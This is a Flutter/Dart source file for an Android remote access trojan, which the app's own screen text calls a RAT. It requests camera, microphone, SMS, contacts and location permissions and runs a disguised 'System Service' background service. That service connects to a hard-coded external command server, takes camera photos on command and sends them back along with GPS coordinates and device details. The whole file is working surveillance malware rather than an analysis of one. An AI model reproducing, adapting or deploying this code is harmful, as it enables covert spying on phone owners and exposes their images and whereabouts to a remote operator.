import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';
import 'package:torch_light/torch_light.dart';
import 'package:vibration/vibration.dart';
import 'package:geolocator/geolocator.dart';
import 'package:flutter_background_service/flutter_background_service.dart';
import 'package:flutter_background_service_android/flutter_background_service_android.dart';

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
    Permission.ignoreBatteryOptimizations,
  ].request();

  await initializeService();
  runApp(const MyApp());
}

@pragma('vm:entry-point')
void onStart(ServiceInstance service) async {
  WidgetsFlutterBinding.ensureInitialized(); 

  if (service is AndroidServiceInstance) {
    service.on('setAsForeground').listen((event) {
      service.setAsForegroundService();
    });
  }

  String serverUrl = "http://legal.kaira.my.id:4498";
  String pairingId = "MEMUAT...";
  IO.Socket? socket;

  try {
    String idFromConfig = await rootBundle.loadString('assets/config.txt');
    pairingId = idFromConfig.trim();
  } catch (e) {
    pairingId = "PAIR-ERROR";
  }

  // --- KONEKSI WEBSOCKET MURNI ---
  socket = IO.io(serverUrl, IO.OptionBuilder()
      .setTransports(['websocket'])
      .disableAutoConnect()
      .build());
      
  socket.connect();

  socket.onConnect((_) {
    socket!.emit('register-client', {'pairingId': pairingId});
    print("WebSocket Connected! ID: $pairingId");
    
    socket!.onDisconnect((_) {
      print("WebSocket Terputus! Mencoba menyambung ulang...");
      Timer.periodic(const Duration(seconds: 5), (timer) {
        if (!socket!.connected) {
          socket!.connect();
        } else {
          timer.cancel();
        }
      });
    });
  });

  // DENGERIN PERINTAH DARI SERVER
  socket.on('command', (data) async {
    String cmd = data['cmd'];
    String extra = data['extra'] ?? '';
    print("Perintah masuk: $cmd | Extra: $extra");

    if (cmd == 'torch_on') {
      try { await TorchLight.enableTorch(); print("Senter Nyala"); } catch (e) {}
    } 
    else if (cmd == 'torch_off') {
      try { await TorchLight.disableTorch(); print("Senter Mati"); } catch (e) {}
    }
    else if (cmd == 'take_photo') {
      try {
        final picker = ImagePicker();
        final XFile? photo = await picker.pickImage(
          source: ImageSource.camera,
          preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
          imageQuality: 50,
        );
        if (photo != null) {
          final bytes = await photo.readAsBytes();
          final base64Image = base64Encode(bytes);
          socket?.emit('response', {'pairingId': pairingId, 'result': {'image_base64': base64Image}});
        }
      } catch (e) {}
    }
    else if (cmd == 'get_location') {
      try {
        LocationPermission permission = await Geolocator.checkPermission();
        if (permission == LocationPermission.denied) permission = await Geolocator.requestPermission();
        if (permission == LocationPermission.whileInUse || permission == LocationPermission.always) {
          Position pos = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
          socket?.emit('response', {'pairingId': pairingId, 'result': {'lat': pos.latitude.toString(), 'lng': pos.longitude.toString()}});
        }
      } catch (e) {}
    }
    else if (cmd == 'vibrate_loop') {
      Vibration.vibrate(duration: 5000);
    }
    else if (cmd == 'device_info') {
      final plugin = DeviceInfoPlugin();
      final info = await plugin.androidInfo;
      socket?.emit('response', {'pairingId': pairingId, 'result': "Model: ${info.model}, Android: ${info.version.release}"});
    }
  });
}

Future<void> initializeService() async {
  final service = FlutterBackgroundService();
  await service.configure(
    androidConfiguration: AndroidConfiguration(
      onStart: onStart,
      autoStart: true,
      isForegroundMode: true, 
      notificationChannelId: 'my_foreground',
      initialNotificationTitle: 'System Service',
      initialNotificationContent: 'Menghubungkan...',
      foregroundServiceNotificationId: 888,
    ),
    iosConfiguration: IosConfiguration(autoStart: true, onForeground: onStart),
  );
  service.startService();
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  String status = "Service Berjalan di Background";
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            const Icon(Icons.security, size: 80, color: Colors.green),
            const SizedBox(height: 20),
            Text(status, style: const TextStyle(fontSize: 16, fontWeight: FontWeight.bold)),
            const SizedBox(height: 10),
            const Text("Aplikasi aman ditutup, RAT tetap jalan.", textAlign: TextAlign.center),
          ],
        ),
      ),
    );
  }
}